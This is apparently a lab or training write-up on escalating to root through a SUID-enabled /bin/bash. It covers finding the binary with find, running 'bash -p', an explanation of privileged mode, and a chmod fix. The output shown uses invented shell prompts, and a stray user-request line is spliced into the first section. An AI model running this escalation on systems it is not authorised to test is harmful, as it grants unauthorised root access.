# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep bash
``` and do not just give me the copy paste i need to write shit

Expected output:

```text
/bin/bash
```

# 2. Exploitation
the exploit command chain:

```bash
bash -p
```
command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ bash -p      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: bash -p

bash -> Executes the Bash shell. Because the binary has the SUID bit set, it starts with root privileges (EUID=0).

-p -> The most important flag. It stands for "privileged mode". By default, Bash will automatically drop its root privileges if it detects that the real user ID (UID) and effective user ID (EUID) do not match (which is exactly what happens with SUID). The -p flag tells Bash: "Do NOT drop the privileges. Keep running as root."

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /bin/bash
```
